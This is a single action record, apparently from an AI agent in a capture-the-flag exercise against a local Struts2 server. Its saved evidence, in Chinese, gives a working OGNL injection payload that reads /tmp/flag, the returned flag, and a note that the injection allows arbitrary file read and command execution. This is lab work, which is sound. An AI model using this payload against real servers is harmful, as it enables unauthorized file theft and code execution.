# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","evidence_content":"主体: http://127.0.0.1:32833/sendMessageAction.action。动作: POST form message=%{#c=new java.util.Scanner(new java.io.File('/tmp/flag')).next()}。观测: HTTP 200 回显 flag{18bda514-8e51-45b5-86d6-e1cdf84ab406}。链路: 先 (new java.io.File('/tmp')).list().length=2、list()[0]=hsperfdata_root、list()[1]=flag 定位文件，再 Scanner 读取。Runtime.exec 与 ProcessBuilder 无 stdout 回显（回显 Process 对象/空），OGNL 求值和 new 均可用。控制含义: Struts2 OGNL 注入可任意读文件/执行命令，flag 已获取，任务核心目标完成。","evidence_id":"s2-ognl-flag-32833","identifier":"evidence_flag"}
```

